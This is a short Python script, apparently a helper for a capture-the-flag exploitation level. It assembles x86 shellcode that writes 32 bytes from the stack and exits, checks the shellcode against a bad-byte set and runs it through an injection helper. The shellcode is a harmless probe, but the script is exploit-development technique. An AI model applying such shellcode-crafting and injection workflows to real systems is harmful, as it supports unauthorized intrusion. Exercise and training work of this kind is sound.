#!/usr/bin/env python3
import solve_level5 as s


def main():
    # int80 write(1, rsp, 32); exit(0). This checks whether 32-bit ABI pointers work.
    sc = s.asm(
        """
        xor eax, eax
        mov al, 4
        xor ebx, ebx
        add bl, 1
        mov ecx, esp
        xor edx, edx
        mov dl, 32
        int 0x80
        xor eax, eax
        add al, 1
        xor ebx, ebx
        int 0x80
        """
    )
    print("len", len(sc), "bad", sorted(set(sc) & s.BAD), sc.hex())
    out = s.run_shellcode(sc)
    print(out.decode("latin-1", errors="replace"))


if __name__ == "__main__":
    main()
